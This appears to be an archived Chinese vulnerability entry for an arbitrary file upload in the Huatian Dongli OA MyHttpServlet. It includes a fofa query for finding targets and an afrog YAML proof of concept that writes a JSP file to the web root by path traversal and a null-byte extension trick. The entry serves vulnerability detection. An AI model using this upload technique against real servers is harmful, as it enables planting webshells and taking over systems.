---
title: 'huatiandongli-myhttpservlet-fileupload: 华天动力 MyHttpServlet 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 华天动力
product: 华天动力MyHttpServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-myhttpservlet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/2F-iLt1jmvgqkw93QmzgjQyXdrqpkIULPYDL_uCeEU7FdaDjsNOHQ7pPTgPYhrFXSSS5W5_LQbgFE6vbm0WSNDYZzYXBMvLBrk4CEo2c1wf-xNwNB6R-_fTuELDsZ58dW5kOTPLEGO9BfA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E7%B3%BB%E7%BB%9Fupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_40550150/article/details/137187172
- https://github.com/MY0723/2022-Hvv-POC/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B%20OA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2258858.html
- https://stack.chaitin.com/vuldb/detail/8145a12f-d02f-4689-92de-999634b6ed1b
- https://stack.chaitin.com/techblog/detail/180
- https://blog.csdn.net/qq_53733257/article/details/135123187
---

# huatiandongli-myhttpservlet-fileupload: 华天动力 MyHttpServlet 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2F-iLt1jmvgqkw93QmzgjQyXdrqpkIULPYDL_uCeEU7FdaDjsNOHQ7pPTgPYhrFXSSS5W5_LQbgFE6vbm0WSNDYZzYXBMvLBrk4CEo2c1wf-xNwNB6R-_fTuELDsZ58dW5kOTPLEGO9BfA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：华天动力MyHttpServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华天动力 MyHttpServlet 任意文件上传fofa: body="/OAapp/WebObjects/OAapp.woa" || body="/OAapp/htpages/app"

## PoC

```yaml
id: huatiandongli-myhttpservlet-fileupload

info:
  name: 华天动力 MyHttpServlet 任意文件上传
  author: zan8in
  severity: critical
  verified: false
  description: |-
    华天动力 MyHttpServlet 任意文件上传
    fofa: body="/OAapp/WebObjects/OAapp.woa" || body="/OAapp/htpages/app"
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkzNjYwODg3Ng==&mid=2247484255&idx=1&sn=593fb55af1dc091ae6a4e94de018dbc2
  tags: huatian,huatiandongli,fileupload
  created: 2024/01/16

set:
  rboundary: randomLowercase(8)
  filename: randomLowercase(6)
  bodystr: randomLowercase(16)
rules:
  r0:
    request:
      method: POST
      path: /OAapp/MyHttpServlet?username=admin
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"../../../../../../webapps/ROOT/{{filename}}.jsp%00.jpg\r\n\
        \r\n\
        {{bodystr}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{filename}}.jsp;.html
    expression: response.status == 200 && response.body.bcontains(bytes(bodystr))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_huatiandongli-myhttpservlet-fileupload-华天动力-myhttpservlet-任意文件上传.yaml`](../../pocs/2025/2025_huatiandongli-myhttpservlet-fileupload-华天动力-myhttpservlet-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-myhttpservlet-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E7%B3%BB%E7%BB%9Fupload.jsp%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_40550150/article/details/137187172
- https://github.com/MY0723/2022-Hvv-POC/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9B%20OA%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2258858.html
- https://stack.chaitin.com/vuldb/detail/8145a12f-d02f-4689-92de-999634b6ed1b
- https://stack.chaitin.com/techblog/detail/180
- https://blog.csdn.net/qq_53733257/article/details/135123187
